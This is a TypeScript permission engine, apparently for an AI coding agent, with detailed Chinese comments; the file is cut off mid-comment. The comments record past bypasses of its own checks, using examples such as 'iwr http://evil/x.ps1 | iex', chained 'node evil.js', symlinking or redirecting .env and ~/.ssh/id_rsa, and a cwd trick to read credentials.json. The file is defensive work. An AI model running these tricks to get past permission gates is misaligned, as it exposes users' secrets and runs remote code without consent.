/**
 * 权限引擎 —— 第 26 / 27 / 28 / 112 / 117 / 133–136 项
 *
 * 判定管线（顺序即语义）：
 *   1. 计划模式的两个豁口（第 117 项）——只读模式下任何写操作都拦
 *   2. 危险命令表（第 28 项）——「一直允许」对表上的命令**无效**
 *   3. deny 规则（第 26 项，剥掉**所有**环境变量前缀后匹配）
 *   4. 🔴 免疫层（第 26 项）——关键路径**任何模式都必须弹窗**，包括绕过模式
 *   5. 权限模式（绕过 / 编辑放行 / 计划 / 默认 / 全拒）
 *   6. 只读白名单（第 27 项）
 *   7. 已授予的「一直允许」（第 133 项，按项目隔离）
 *   8. allow 规则（第 112 项：只剥安全白名单内的变量前缀）
 *   9. 都没命中 → 问用户
 */

import { existsSync, mkdirSync, readFileSync, statSync, writeFileSync } from "node:fs";
import { homedir } from "node:os";
import { isAbsolute, join, relative, resolve } from "node:path";
import { ErrorKind, TideError } from "../errors.ts";
import { log } from "../log/logger.ts";
import { paths, projectSlug } from "../paths.ts";
import { PermissionMode, type PermissionRequest } from "../core/port.ts";
import {
  RuleAction,
  canonicalizePath,
  checkDangerous,
  checkImmune,
  decideByRules,
  extractFileAccess,
  isReadOnlyCommand,
  parseRule,
  resolveLinks,
  resolveWriteTarget,
  segmentCommand,
  singleQuoteIsQuote,
  stripEnvPrefix,
  stripRedirects,
  type CommandSegments,
  type PermissionRule,
} from "./rules.ts";

/**
 * 哪些工具的参数是**一条可以链起来的命令行**。
 *
 * 只有它们需要 A 类那套拆段——文件工具的 `argText` 是一条路径，
 * 里面的 `;`、`&` 是文件名的一部分，切了反而错。
 *
 * ⚠️ 认不出的工具（含 MCP）走 `describeCallForPermission` 的兜底分支，
 * `argText` 是原始 JSON，同样不该拆。
 */
function isCommandTool(toolName: string): boolean {
  return toolName === "run_command" || toolName === "powershell";
}

/**
 * 🔴 第 196 项：**声明了只读、但仍然要按参数逐个授权的工具**。
 *
 * 「只读」说的是**不改本地状态**；而网页抓取是**往外发请求**——
 * 被授权的对象是那个域名，不是"读不读"。
 *
 * ## 为什么单列这一档（项目主人 2026-07-29 拍板）
 *
 * 判定链里「⑥ 只读工具直接放行」排在「⑧ allow/ask 规则」**前面**，
 * 而 `web_fetch` 声明了 `readOnly: true` → 走到 ⑥ 就返回了，
 * **第 109 项那条「按域名授权」于是只剩 deny 那一半能用**（deny 在 ③，排在前面）。
 *
 * 🔴 核过原文：**第 27 项说的是「ls、cat、git status 这类**命令**白名单，按段免审」，
 * 并没有说"所有声明只读的工具一律免审"**——那一步是实现时放宽的。
 * 网页抓取该有**自己那道权限弹窗**，「一直允许」记的就是 `domain:<主机名>`，
 * 它不该落进只读免审那一档。
 *
 * 这一档同时决定「一直允许」记什么：**记这个参数本身，不加 `:*` 通配**——
 * 授权对象就是那一个域名，加了通配就等于顺手放宽了授权范围。
 */
function grantsByExactArgument(toolName: string): boolean {
  return toolName === "web_fetch";
}

export const Verdict = {
  Allow: "allow",
  Ask: "ask",
  Deny: "deny",
} as const;

export type Verdict = (typeof Verdict)[keyof typeof Verdict];

/**
 * 一次权限判定要问的事。**`decide` / `decideChain` / `decideOne` 三处共用这一份。**
 *
 * 🔴 **抽出来是为了堵一个类型上的谎**（2026-08-01 全量 review）：
 * 这组字段原来在三处各写了一遍，而 `decideChain` 那一份**漏了 `cwd`**。
 * 运行时它靠 `{...options}` 展开侥幸传了下去（所以第 218 项那道闸实际生效），
 * 但**类型在说谎**——将来任何一处改成显式解构，`cwd` 就会静默消失，
 * 而后果正是第 218 项修过的那个：把路径挪进 `cwd` 同时躲开免疫层和可写边界。
 *
 * 三份同形的参数列表本来就是 Data Clumps；这里的代价是它**已经错了一次**。
 */
export interface PermissionQuery {
  toolName: string;
  argText: string;
  mode: PermissionMode;
  readOnlyTool: boolean;
  writePaths?: string[];
  /**
   * 🔴 第 218 项：命令的**实际工作目录**（`run_command` 的 `cwd` 入参）。
   *
   * 不传就按工作区根算。传了它，命令里的相对路径一律以它为基准解析——
   * 缺了这个参数，两道闸会被同一招绕过去，见 `decideOne` 里那段注释。
   */
  cwd?: string;
}

export interface PermissionDecisionResult {
  verdict: Verdict;
  /** 为什么这么判——弹窗和日志都要显示，用户才知道发生了什么。 */
  reason: string;
  /** 🔴 免疫层命中：界面**不许**自作主张跳过这个弹窗。 */
  immune: boolean;
  /** 供「一直允许」写进授权记录的规则模式。 */
  rulePattern?: string;
  /** 命中危险命令表时，「一直允许」这一档要禁掉（第 28 项）。 */
  forbidAlways: boolean;
}

/** 第 133 项：「一直允许」的授权记录，**按项目隔离，不随仓库共享**。 */
interface GrantFile {
  version: 1;
  grants: string[];
}

export class GrantStore {
  private readonly file: string;
  private grants = new Set<string>();

  constructor(workspaceRoot: string) {
    // 第 133 项：存**用户数据目录**里，按项目隔离——
    // 在一个项目里允许了 `npm run dev`，不该自动在另一个项目也放行。
    // 不随仓库共享是因为它是个人授权，进了 git 就成了「clone 下来就自带一堆放行」。
    this.file = join(paths.grantsDir, `${projectSlug(workspaceRoot)}.json`);
    this.load();
  }

  private load(): void {
    if (!existsSync(this.file)) return;
    try {
      const data = JSON.parse(readFileSync(this.file, "utf8")) as GrantFile;
      this.grants = new Set(data.grants ?? []);
    } catch (err) {
      // 授权记录坏了不该让程序起不来，但要留痕并从空开始（宁可多问几次）。
      log.warn("permission.grants_unreadable", { file: this.file, error: String(err) });
    }
  }

  has(pattern: string): boolean {
    return this.grants.has(pattern);
  }

  add(pattern: string): void {
    this.grants.add(pattern);
    try {
      mkdirSync(join(this.file, ".."), { recursive: true });
      const data: GrantFile = { version: 1, grants: [...this.grants] };
      writeFileSync(this.file, JSON.stringify(data, null, 2), "utf8");
    } catch (err) {
      // Fail loud：存不下就说，否则用户会奇怪「我明明点了一直允许」。
      log.error("permission.grant_save_failed", err, { file: this.file });
      process.stderr.write(`⚠️  「一直允许」没能存下来：${this.file}\n`);
    }
  }
}

/** 两个路径是不是同一个文件。Windows 上大小写不敏感。 */
function samePath(a: string, b: string): boolean {
  const norm = (p: string): string => {
    // macOS 的 /tmp、/var 等常用目录本身是符号链接（/private/tmp、/private/var）。
    // 权限判定必须拿真实落点比较，否则同一文件换个写法就会被判成「工作区外」。
    const abs = canonicalizePath(p, process.cwd());
    return process.platform === "win32" ? abs.toLowerCase() : abs;
  };
  return norm(a) === norm(b);
}

export interface PermissionEngineOptions {
  workspaceRoot: string;
  rules?: PermissionRule[];
  /** 第 135 项：工作区之外的可写目录。 */
  extraWritableDirs?: string[];
  grants?: GrantStore;
  /**
   * 计划模式下唯一允许写的文件（第 70/144 项）。
   * 不给就等于计划模式下什么都写不了——那样模型连计划都没法写。
   */
  planFile?: string;
}

export class PermissionEngine {
  private readonly workspaceRoot: string;
  private readonly rules: PermissionRule[];
  private readonly extraWritableDirs: string[];
  private readonly grants: GrantStore;
  private readonly planFile: string | undefined;

  constructor(options: PermissionEngineOptions) {
    this.workspaceRoot = canonicalizePath(options.workspaceRoot, process.cwd());
    this.rules = options.rules ?? [];
    this.extraWritableDirs = (options.extraWritableDirs ?? []).map((d) =>
      canonicalizePath(d, process.cwd()),
    );
    this.grants = options.grants ?? new GrantStore(options.workspaceRoot);
    this.planFile =
      options.planFile === undefined
        ? undefined
        : canonicalizePath(options.planFile, process.cwd());
    this.warnOnBroadRules();
    this.detectShadowedRules();
  }

  /** 第 134 项：**过宽规则当场警告**。 */
  private warnOnBroadRules(): void {
    for (const rule of this.rules) {
      if (rule.action !== RuleAction.Allow) continue;
      if (rule.argPattern === undefined || rule.argPattern === "*") {
        const text = `${rule.toolName}${rule.argPattern ? `(${rule.argPattern})` : ""}`;
        log.warn("permission.broad_rule", { rule: text, source: rule.source });
        process.stderr.write(
          `⚠️  权限规则「${text}」（来自${rule.source}）太宽了——它会放行这个工具的**所有**调用。\n` +
            `    建议写具体一点，比如 ${rule.toolName}(npm run test:*)。\n`,
        );
      }
    }
  }

  /**
   * 第 134 项：**启动时检测影子规则**——那些被上层规则完全遮蔽、永远不会生效的。
   * 防的是「你以为配了其实没用」：权限配置是安全边界，静默失效比报错危险得多。
   */
  private detectShadowedRules(): void {
    const shadowed: string[] = [];
    for (let i = 0; i < this.rules.length; i += 1) {
      const rule = this.rules[i];
      if (!rule || rule.action === RuleAction.Deny) continue;
      for (const other of this.rules) {
        if (other === rule) continue;
        if (other.action !== RuleAction.Deny) continue;
        if (other.toolName !== rule.toolName) continue;
        // deny 无参数模式 = 拦这个工具的全部，那这条 allow/ask 永远不会生效。
        if (other.argPattern === undefined) {
          shadowed.push(`${rule.toolName}${rule.argPattern ? `(${rule.argPattern})` : ""}`);
          break;
        }
      }
    }
    if (shadowed.length > 0) {
      log.warn("permission.shadowed_rules", { shadowed });
      process.stderr.write(
        `⚠️  这些权限规则永远不会生效（被同工具的拒绝规则完全遮蔽）：\n` +
          shadowed.map((s) => `    - ${s}`).join("\n") +
          `\n    要么删掉它们，要么调整那条拒绝规则。\n`,
      );
    }
  }

  /** 第 135 项：路径是否在可写范围内（工作区 + 声明的扩展目录）。 */
  isWritablePath(path: string, base?: string): boolean {
    const abs = canonicalizePath(path, base ?? this.workspaceRoot);
    const roots = [this.workspaceRoot, ...this.extraWritableDirs];
    return roots.some((root) => {
      const rel = relative(root, abs);
      return rel === "" || (!rel.startsWith("..") && !isAbsolute(rel));
    });
  }

  /**
   * 判定一次工具调用。
   * @param argText 用于规则匹配的参数文本（命令工具就是命令本身，文件工具是路径）
   * @param writesPaths 这次调用会写哪些路径（文件工具传目标路径）
   */
  decide(options: PermissionQuery): PermissionDecisionResult {
    /**
     * 🔴 **A 类：链式命令先拆段，每一段独立判，往严的方向合并。**
     *
     * 不拆的后果（P0-4）：一条 `run_command(npm run test:*)` 的 allow 规则，
     * 遇到 `npm run test && node evil.js` **整条放行**——用户以为自己只放行了跑测试。
     *
     * 合并规则就是第 26 项那条「拒绝 > 询问 > 允许」：
     * 任何一段说拒就是拒，任何一段说问就是问，**全都说行才是行**。
     */
    if (isCommandTool(options.toolName)) {
      // 🔴 按**真正要跑它的那个 shell** 的引号语法拆——cmd.exe 上单引号不是引号，
      //    吃默认值的话 `'x && rm -rf y'` 会被当成一段直接放行。见 `singleQuoteIsQuote`。
      const parsed = segmentCommand(options.argText, singleQuoteIsQuote(options.toolName));
      const multi = parsed.segments.length > 1 || parsed.wrappers.length > 0 || parsed.opaque;
      if (multi) return this.decideChain(options, parsed);
    }
    return this.decideOne(options);
  }

  /**
   * 拆段之后的合并判定。
   *
   * ⚠️ **整条原文也要判一遍**：拆段是为了不漏掉后面几段，
   * 不是为了把原文放过——`checkImmune` 之类是按整串文本匹配的，
   * 只判段落会漏掉跨段的形态。原文那一遍只用来"往严里合"，不用来放行。
   */
  private decideChain(
    options: PermissionQuery,
    parsed: CommandSegments,
  ): PermissionDecisionResult {
    const perSegment = parsed.segments.map((segment) =>
      this.decideOne({ ...options, argText: segment }),
    );
    const whole = this.decideOne(options);

    /**
     * 🔴 原文那一遍只收**两种**结论，别的一律丢掉：
     *
     *   - `Deny`：拒绝规则、计划模式这些，跨段也得算数
     *   - `Ask` **且 `immune`**：免疫层是「任何模式都要弹窗」的最后一道闸，不许被拆段绕开
     *
     * ⚠️ 剩下那种 `Ask`（"没有匹配的规则"）**必须丢掉**。
     * 原文是 `sudo npm run test`，规则写的是 `npm run test:*`——原文当然匹配不上，
     * 那正是拆段和剥包装器要解决的问题。把它算进来的话，
     * 「每一段都放行」这条正路永远走不到，剥包装器等于白做。
     */
    const fromWhole =
      whole.verdict === Verdict.Deny || (whole.verdict === Verdict.Ask && whole.immune)
        ? [whole]
        : [];

    const deny = [...perSegment, ...fromWhole].find((d) => d.verdict === Verdict.Deny);
    if (deny !== undefined) return deny;

    const ask = [...perSegment, ...fromWhole].find((d) => d.verdict === Verdict.Ask);
    if (ask !== undefined) {
      return {
        ...ask,
        reason: `${ask.reason}（这条命令有 ${parsed.segments.length} 段，逐段判的）`,
        // 🔴 链式命令不给「一直允许」：记下来的模式只覆盖第一段，
        // 下次换个尾巴就自动放行了——那正是这个 bug 的另一种形态。
        forbidAlways: true,
      };
    }

    /**
     * 🔴 每一段都说行，但**解析不动的部分一票否决**。
     * 看不懂就问，不许因为"没看出问题"而放行。
     */
    if (parsed.opaque) {
      return {
        verdict: Verdict.Ask,
        reason: "这条命令里有解析不动的部分（嵌套 shell／剥不干净的包装器），拆不清就得你来看一眼",
        immune: false,
        forbidAlways: true,
        rulePattern: this.buildGrantPattern(options.toolName, options.argText),
      };
    }

    /**
     * 🔴 **危险命令表要拿整条原文再判一次**（2026-08-04 第三轮审出来的）。
     *
     * ## 为什么单独摆在这里，而不是并进上面那个 `fromWhole`
     *
     * 上面那一遍收的是 `decideOne(整条原文)` 的**裁决**，而危险命令表在
     * `decideOne` 里排在规则匹配**后面**：装了 `allow powershell(iwr:*)` 之后，
     * 整条原文先被那条 allow 规则命中并返回 `Allow`，**根本走不到危险命令表**。
     * 所以要的不是"多收一种裁决"，是**直接拿原文去问那张表**。
     *
     * ## 这张表的两条为什么非得看整条原文
     *
     * `curl…|sh` 和 `iwr…|iex` 的正则**本身要求含管道**（`\bcurl\b[^|]*\|\s*(ba)?sh`），
     * 而 `|` 正是 `CHAIN_OPERATORS`——拆完段之后**任何一段都不可能匹配上**。
     * 实测（装 `allow powershell(iwr:*)` + `allow powershell(iex:*)`）：
     *
     * ```
     * iwr http://evil/x.ps1 | iex   → 🔴 allow 零弹窗
     * ```
     *
     * 也就是说这道闸自己理由栏里举的那两个例子，正是它永远打不响的那两条——
     * 和前两轮那两条 P0 一模一样的形状。
     *
     * ## 摆在最后一步（只把 Allow 改成 Ask），是为了不牵连
     *
     * 前面任何一段已经给出 Deny／Ask 的，走原来的路、文案一个字不改。
     *
     * ⚠️ **绕过模式不管**：`decideOne` 在绕过模式下也是先返回 `Allow`、
     * 走不到危险命令表的（第 26 项：绕过模式只剩免疫层这一道闸）。
     * 这里照同一个口径，否则就是偷偷改了绕过模式的语义。
     */
    if (options.mode !== PermissionMode.BypassPermissions) {
      const wholeDanger = checkDangerous(options.argText);
      if (wholeDanger.dangerous) {
        return {
          verdict: Verdict.Ask,
          reason: `这是危险命令——${wholeDanger.why}`,
          immune: false,
          // 危险命令「一直允许」无效，每次重问（第 28 项）。
          forbidAlways: true,
        };
      }
    }

    const wrapperNote =
      parsed.wrappers.length > 0 ? `（剥掉了 ${parsed.wrappers.join("、")}）` : "";
    return {
      verdict: Verdict.Allow,
      reason: `${parsed.segments.length} 段命令逐段都放行${wrapperNote}`,
      immune: false,
      forbidAlways: false,
    };
  }

  /** 判定**一条**命令（或一次文件工具调用）。拆段之前的原逻辑。 */
  private decideOne(options: PermissionQuery): PermissionDecisionResult {
    const { toolName, argText, mode, readOnlyTool } = options;
    const writePaths = options.writePaths ?? [];
    /**
     * 🔴 **相对路径要以命令真正的工作目录为基准**（2026-07-31 审出来的，第 218 项）。
     *
     * `run_command` 收 `cwd` 入参，而权限这边曾经完全看不见它——
     * `describeCallForPermission` 只把 `command` 交出来。同一招废掉两道闸：
     *
     *   ① **免疫层**：`cat -n credentials.json` 配上
     *      `cwd: "…/AppData/Local/Tide"`——路径写在命令里会撞免疫表，
     *      挪进 `cwd` 就隐身了，密钥文件直接读出来；
     *   ② **第 135 项可写边界**：`echo x > important.txt` 配上
     *      `cwd: "<别的项目>"`——`isWritablePath` 拿工作区根去解析那个相对路径，
     *      判成"在工作区里"，`acceptEdits` 模式下直接放行，写到工作区外面。
     *
     * 现在基准是真实 cwd，两处都对得上了。
     */
    const base = options.cwd ?? this.workspaceRoot;

    // 命令类工具：把命令里的文件访问也扒出来（第 26 项两个补丁 + 第 117 项①）。
    const fileAccess = extractFileAccess(argText);
    const allWrites = [...writePaths, ...fileAccess.writes];

    // ── 1. 计划模式（第 117 项两个豁口都堵）──
    /**
     * 🔴 **「能写计划文件」是免掉写那一侧的两道闸，不是整个权限层不走**
     * （2026-08-04 第四轮审出来的 P0）。
     *
     * ## 病灶
     *
     * 原来 `onlyPlanFile` 命中就当场 `return Allow`，而这个 return 排在
     * 拒绝规则、**免疫层**、危险命令表**全部前面**。于是（实测，走 `checkToolPermission`）：
     *
     * ```
     * 计划模式（第 69 项：模型可以自己进，不需要用户批准）：
     *   type .env > <计划文件>              → 🔴 ALLOW 零弹窗
     *   type ~/.ssh/id_rsa > <计划文件>     → 🔴 ALLOW 零弹窗
     *   装了 deny read_file(.env) 也一样    → 🔴 ALLOW 零弹窗
     *   对照 echo x > 别的文件              → Deny   ← 这条一直是好的
     * ```
     *
     * **判据本身没错**（精确路径全等，`.env` 确实不是计划文件），
     * 错的是它**只看了写的那一侧就下了整条命令的结论**——而计划文件的路径
     * 就印在工具回话里，读进去的东西随 `exit_plan` 一起回到上下文。
     * 第 144 项防的是"拿计划文件当幌子改别的文件"，这是**同一形状的读那一向**。
     *
     * ## 修法
     *
     * 改成一个标记，只免掉两件事：
     *   ① 「计划模式下不许写文件」——本来就是这个豁口的意思；
     *   ② 第 135 项「写到工作区外面」——计划文件住在会话目录，天然在工作区外。
     * **其余的闸一道都不少走**，最后才凭这个标记免掉弹窗。
     */
    let planFileWriteExempt = false;
    if (mode === PermissionMode.Plan) {
      // 🔴 唯一的豁口：**计划文件本身可以写**（第 70/144 项）。
      // 不开这个口，模型在计划模式里连计划都写不了。
      // 判定走精确路径比对，不是"路径里含 plan"这种模糊匹配——
      // 那等于给了一个「随便建个叫 plan 的文件就能绕过」的后门。
      planFileWriteExempt =
        this.planFile !== undefined &&
        allWrites.length > 0 &&
        allWrites.every((p) => samePath(p, this.planFile as string));

      if (!planFileWriteExempt && (!readOnlyTool || allWrites.length > 0)) {
        return {
          verdict: Verdict.Deny,
          reason:
            allWrites.length > 0
              ? `计划模式下不许写文件（这次会写：${allWrites.join("、")}）`
              : "计划模式下只能做只读操作",
          immune: false,
          forbidAlways: true,
        };
      }
    }

    if (mode === PermissionMode.DenyAll) {
      return { verdict: Verdict.Deny, reason: "当前处于全拒模式", immune: false, forbidAlways: true };
    }

    // ── 2. 危险命令表（第 28 项）──
    const danger = checkDangerous(argText);

    // ── 3. deny 规则：剥掉**所有**环境变量前缀再匹配（第 112 项）──
    const forDeny = stripEnvPrefix(argText, false);
    const denyHit = decideByRules(this.rules, toolName, forDeny.command);
    if (denyHit?.action === RuleAction.Deny) {
      return {
        verdict: Verdict.Deny,
        reason: `被拒绝规则拦下：${denyHit.rule.toolName}${denyHit.rule.argPattern ? `(${denyHit.rule.argPattern})` : ""}（来自${denyHit.rule.source}）`,
        immune: false,
        forbidAlways: true,
      };
    }

    // 第 26 项补丁①：读写文件的拒绝规则**延伸到命令行**。
    /**
     * 🔴 第 26 项：**软链要解开再判一遍。**
     *
     * 原文：「读写文件的拒绝规则延伸到命令行……**且解析符号链接**」。
     * 少了这一步，`ln -s ~/.ssh/id_rsa ./key` 之后 `cat ./key` 就把
     * 拒绝规则和下面那道免疫层**一起绕过去了**——两道闸都是纯文本匹配，看不出来。
     *
     * 解析不出来的（不存在、没权限、压根不是路径）返回 undefined，按原文判即可。
     *
     * ⚠️ **候选数量的口径 2026-08-01 变了**：这里原来写着"通常就一两个"，
     * 那时读路径只从 5 个命令后面抽。现在 `extractFileAccess` 不看命令名、
     * 全收非 flag token（见那边注释：漏一个命令就等于免疫层瞎一个），
     * 所以一条长命令可能有十几个候选。**代价仍然可以接受**：
     * 每个候选就是一次 `lstat`，而多收的失败方向是"多问一次"、不是"多放行一次"。
     */
    const rawPaths = [...allWrites, ...fileAccess.reads];
    const linkTargets = rawPaths
      .map((p) => resolveLinks(p, base))
      .filter((p): p is string => p !== undefined);
    /**
     * 🔴 相对路径**展开成绝对路径也要判一遍**（第 218 项）。
     *
     * 规则和免疫表都是纯文本匹配：命令里写的是 `credentials.json`，
     * 而免疫表认的是 `(^|[\\/])credentials\.json$` 这种带路径的形状——
     * 光有裸文件名，`cwd` 指到哪里都看不出来。补上以 `base` 展开的绝对形式，
     * 免疫表就能认出它其实是数据目录下那份密钥。
     */
    const absForms = rawPaths
      .filter((p) => !isAbsolute(p))
      .map((p) => resolve(base, p));
    /**
     * 🔴 **计划文件自己要从候选里摘掉**（第四轮那条 P0 的修法的另一半）。
     *
     * 它常常就住在 `.tide/` 底下（`~/.tide/sessions/<id>/plan.md`），
     * 而 `.tide` **整个目录在免疫表上**。不摘掉它，第 70/144 项定死的
     * 「写计划文件不弹窗」这个豁口，在那种布局下会变成"每写一次计划弹一次窗"。
     *
     * ⚠️ **摘的只有计划文件本身**——同一条命令里读了什么、写了别的什么，照旧全查。
     * 这正是原来那个 bug 和这个豁免的分界：豁免的是**这一个已知的写目标**，
     * 不是"这条命令"。
     */
    const exemptPlanPath = (p: string): boolean =>
      planFileWriteExempt && this.planFile !== undefined && samePath(p, this.planFile);
    const pathsToCheck = [...new Set([...rawPaths, ...absForms, ...linkTargets])].filter(
      (p) => !exemptPlanPath(p),
    );

    /**
     * 🔴 **"读写"是两个字，而这里曾经只查了「写」那一半**（2026-07-31 审出来的）。
     *
     * 上面那句注释写着"读写文件的拒绝规则延伸到命令行"，代码却写死了 `"edit_file"`。
     * 于是最自然的那条规则 `deny read_file(.env)` **只挡得住读文件工具，挡不住 `cat .env`**——
     * 实测过：装上这条规则跑 `cat .env`，拿到的是免疫层给的 `ask`，**不是规则给的 `deny`**。
     * 用户以为自己划了红线，在命令行上一道都没有。**声称有、实际没有，比明着没有更坏。**
     *
     * 现在三种文件工具的规则全查一遍。
     * 🔴 **读路径也照旧过一遍写工具的规则**（本来就是这样，保留）：
     * 一条 `deny edit_file(x)` 表达的是"别碰这个文件"，
     * 退成"能读不能写"是把已有的闸放松了，不是修 bug。
     */
    const FILE_RULE_TOOLS = ["read_file", "edit_file", "write_file"] as const;
    /**
     * 🔴 **用户规则只拿"看起来像路径"的候选去匹配**（2026-08-02 修的一条回归）。
     *
     * ## 为什么这一层要收窄，而下面免疫层不收
     *
     * `extractFileAccess` 现在不看命令名、非 flag token 全收（那是为了堵
     * 「命令表漏一个命令、免疫层就瞎一个」）。**多收对免疫表是安全的**——
     * 那是一张**固定的、窄的**表（`.env`／`id_rsa`／`credentials.json`…），
     * 误报的代价是多弹一次窗。
     *
     * **但对用户规则不安全**：用户写的是 `deny edit_file(build*)` 这种**任意模式**，
     * 而 `build`／`test`／`dist`／`src` 既是常见目录名、**又是命令里的动词**。
     * 实测（我自己引入的回归）：
     *
     * ```
     * deny edit_file(build*) + `npm run build`         → deny
     * deny read_file(test*)  + `npm test -- --grep foo` → deny
     * ```
     *
     * 🔴 而 deny 排在只读白名单和权限模式**之前**——**显式 allow 规则盖不住它，
     * 绕过模式也照拦**。用户会发现自己配了一条规则之后某些命令彻底跑不了，
     * 且完全看不出为什么。
     *
     * 我当初的推理是「多收的失败方向永远是"多问一次"」——**那句话错了**：
     * 它也会产生 `deny`，而 deny 是硬拦、不可覆盖。
     *
     * ## 判据：宁可多收，但裸命令词不算路径
     *
     * 含 `/` 或 `\`、以 `.` 开头、有扩展名、或是绝对路径 —— 这四样任一就算。
     * `.env`／`settings.json`／`src/x` 全在内；`build`／`test`／`run` 全在外。
     *
     * ⚠️ **代价说清楚**：`deny read_file(id_rsa)` 这种**给裸文件名写的规则**
     * 匹配不到 `less id_rsa` 了。安全底线仍在——`id_rsa` 在免疫表上，
     * 下面那一层照旧全收，仍然给 `ask` 且 `immune`（任何模式都要弹窗）。
     * 丢的只是"用户显式画的红线"对裸名字那一档。
     */
    const looksLikePath = (p: string): boolean =>
      p.includes("/") || p.includes("\\") || p.startsWith(".") || /\.[A-Za-z0-9]+$/.test(p);
    for (const path of pathsToCheck.filter(looksLikePath)) {
      for (const ruleTool of FILE_RULE_TOOLS) {
        const pathHit = decideByRules(this.rules, ruleTool, path);
        if (pathHit?.action === RuleAction.Deny) {
          return {
            verdict: Verdict.Deny,
            reason: `命令里碰到了被拒绝的路径：${path}（${ruleTool} 规则，来自${pathHit.rule.source}）`,
            immune: false,
            forbidAlways: true,
          };
        }
      }
    }

    // ── 4. 🔴 免疫层：关键路径任何模式都要弹窗，绕过模式也不例外 ──
    // 🔴 第 26 项：免疫层同样要看**解开软链之后**的路径（见上面那段注释）。
    /**
     * 🔴 整串命令文本里也要把计划文件那一段抹掉，理由同 `exemptPlanPath`——
     * 否则 `type .env > ~/.tide/…/plan.md` 里的 `.tide` 会先命中，
     * 看上去"拦住了"，实际拦的是计划文件、不是 `.env`，
     * 而**换个不带 `.tide` 的数据目录（Windows 就是 `AppData\Local\Tide`）就一点没拦**。
     */
    const argForImmune = planFileWriteExempt
      ? allWrites.reduce((text, w) => text.split(w).join(" "), argText)
      : argText;
    const immuneTargets = [argForImmune, ...pathsToCheck];
    for (const target of immuneTargets) {
      const immune = checkImmune(target);
      if (immune.immune) {
        return {
          verdict: Verdict.Ask,
          reason: `碰到了关键路径——${immune.why}`,
          immune: true, // 界面不许跳过
          forbidAlways: true, // 这种也不给「一直允许」
          rulePattern: `${toolName}(${argText.slice(0, 60)})`,
        };
      }
    }

    /**
     * 第 135 项：写到可写范围之外要问。相对路径按真实 cwd 解析（第 218 项）。
     *
     * 🔴 **原路径和解开软链之后的落点都要判**（2026-08-04 第三轮补的）。
     *
     * 上面读那一半早就 `resolveLinks` 过了（见 `pathsToCheck`），
     * **写这一半却一直拿的是原始字符串**——而 `isWritablePath` 只做字符串比较。
     * 于是工作区里一个指向外面的目录联接就能穿出去，`acceptEdits` 下零弹窗。
     * 详见 `resolveWriteTarget` 的注释（它还管"文件还不存在"那种形态）。
     */
    // 🔴 计划文件天然住在会话目录（工作区外），这一道对它豁免——见本函数开头那段。
    for (const path of planFileWriteExempt ? [] : allWrites) {
      const real = resolveWriteTarget(path, base);
      const outside = !this.isWritablePath(path, base) || !this.isWritablePath(real, base);
      if (outside) {
        // 说清是"这个字面路径在外面"还是"它顺着链指到外面去了"——不许编造诊断。
        const viaLink = this.isWritablePath(path, base);
        return {
          verdict: Verdict.Ask,
          reason: viaLink
            ? `要写到工作区外面：${path} 顺着软链/目录联接指向 ${real}`
            : `要写到工作区外面：${path}`,
          immune: false,
          forbidAlways: false,
          rulePattern: `${toolName}(${path})`,
        };
      }
    }

    // ── 5. 权限模式 ──
    if (mode === PermissionMode.BypassPermissions) {
      // 走到这里说明免疫层没命中——绕过模式放行。
      return { verdict: Verdict.Allow, reason: "绕过模式", immune: false, forbidAlways: false };
    }

    // 危险命令：**「一直允许」对它无效，每次重问**（第 28 项）。
    if (danger.dangerous) {
      return {
        verdict: Verdict.Ask,
        reason: `这是危险命令——${danger.why}`,
        immune: false,
        forbidAlways: true,
      };
    }

    /**
     * 🔴 走到这里，拒绝规则、免疫层、危险命令表**都已经放行了**——
     * 「写计划文件」这一档到这一步才真的可以免弹窗（见本函数开头那段 P0）。
     * 摆在这个位置是判据：**它免的是打扰，不是安全**。
     */
    if (planFileWriteExempt) {
      return { verdict: Verdict.Allow, reason: "计划模式：写计划文件", immune: false, forbidAlways: false };
    }

    if (mode === PermissionMode.AcceptEdits && !readOnlyTool && allWrites.length > 0) {
      // 编辑放行模式：写文件自动过，但上面的免疫层和危险命令表已经先拦过了。
      return { verdict: Verdict.Allow, reason: "编辑放行模式", immune: false, forbidAlways: false };
    }

    // ── 6. 只读白名单（第 27 项）──
    // 🔴 第 196 项：按参数授权的那一档**不吃这道免审**，否则第 109 项形同虚设。
    if (readOnlyTool && !grantsByExactArgument(toolName)) {
      return { verdict: Verdict.Allow, reason: "只读工具", immune: false, forbidAlways: false };
    }
    if (isReadOnlyCommand(argText)) {
      return { verdict: Verdict.Allow, reason: "命中内置只读白名单", immune: false, forbidAlways: false };
    }

    /**
     * 🔴 **第 224 项（2026-07-31 拍板）：「命令可以跑」不等于「它往哪儿写都行」。**
     *
     * 下面第 7、8 两步——「一直允许」和 allow 规则——都是拿**整条命令串**匹配的，
     * 于是重定向被当成了"参数的一部分"。实测复现：装一条
     * `allow run_command(git log:*)`（意思是"让它看 git 历史"），
     * `git log --oneline > src/cli.ts` **判 allow、零弹窗、直接覆盖源码**。
     * 第 135 项那道越界闸拦得住写到工作区**外**，所以危害圈在工作区内——
     * **而工作区内正是你的代码**。
     *
     * 落法：这两步匹配之前先把重定向剥掉；带重定向的一律降级成「问一次」。
     * 上面第 3 步（deny 规则查三种文件工具）和第 4 步（免疫层）已经拿
     * `pathsToCheck` 判过写路径了，所以剥掉之后**没有放松任何东西**：
     * 该拦的已经拦了，剩下的只是从"顺带放行"降级成"要问一次"。
     *
     * 🔴 **两步必须一起改**（第 223 项的教训，这条差点又栽一次）：
     * 第一版只改了第 8 步，于是弹窗上那颗「一直允许」按钮**成了通往同一个洞的正门**——
     * 用户点一次记下 `run_command(git log:*)`，下一条 `git log > 任意文件` 就从
     * 第 7 步原样放行了。**修复自己造了一条回到洞里的路**，实跑复现过。
     *
     * 🔴 **最终落法是「记精确形态」，不是「禁掉一直允许」**——两条路都能堵住这个洞，
     * 拍的是前者（`buildGrantPattern` 里那一段：带重定向就记整条命令的精确形态，
     * 不加 `:*`）。所以带重定向的 Ask 仍然 `forbidAlways: false`：
     * 「一直允许」照给，只是它记的东西**放不宽**——换个写目标就是另一个模式、
     * 会重新问一次。
     *
     * ⚠️ 这里原来写的是「一律 `forbidAlways: true`」，那是**被否掉的选项①的残留**，
     * 和下面代码正好相反（2026-08-01 全量 review 查出）。
     * 注释和代码打架时最坏的地方在于：下一个人会以为代码写错了、跑去"修"它。
     *
     * ⚠️ **剥完只用于匹配规则，不动真正执行的命令**——`argText` 一个字节没改，
     * 引擎本来也只返回判决、不返回命令。
     */
    const redirect = stripRedirects(argText);

    // ── 7. 已授予的「一直允许」（第 133 项）──
    /**
